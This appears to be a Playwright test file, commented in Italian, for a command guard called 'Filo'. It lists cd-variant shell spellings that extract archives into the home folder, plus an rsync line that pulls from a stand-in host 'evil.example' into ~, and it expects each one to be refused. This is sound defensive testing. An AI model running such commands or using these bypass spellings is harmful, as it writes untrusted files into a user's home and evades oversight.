// Verifica #3461, giro 4: una copia o un'estrazione nella cartella personale dopo un cambio di cartella (o una condizione) in
// una grafia che la shell accetta e Filo no. Atteso «no» dopo una lettura, come per la stessa riga scritta con `cd ..`.
import { test, expect } from '@playwright/test';
import { linux, windows, dopoUnaLettura } from './banco.mjs';

const cmd = windows('cmd');
const ps = windows('powershell');
const CASI = [
  ['cd.. && tar -xkf Downloads\\x.zip', cmd], ['cd..&tar -xkf Downloads\\x.zip', cmd], ['cd/d %USERPROFILE% && tar -xkf Downloads\\x.zip', cmd],
  ['cd\\Users\\Anna && tar -xkf Downloads\\x.zip', cmd], ['if exist x xcopy /E x %USERPROFILE%', cmd],
  ['cd..; tar -xkf Downloads\\x.tar', ps], ['Push-Location ~; tar -xkf Downloads\\x.tar', ps],
  ['builtin cd ~ && unzip Downloads/x.zip', linux()], ['command cd ~ && unzip Downloads/x.zip', linux()], ['CDPATH= cd ~ && unzip Downloads/x.zip', linux()],
  ['rsync -a evil.example::mod ~', linux()],
];

test('r1 la casa raggiunta con un cambio di cartella scritto in un altro modo è un no dopo una lettura', () => {
  expect(dopoUnaLettura('cd .. && tar -xkf Downloads\\x.zip', cmd)).toBe('no');
  expect(CASI.filter(([c, ctx]) => dopoUnaLettura(c, ctx) !== 'no').map(([c]) => c)).toEqual([]);
});
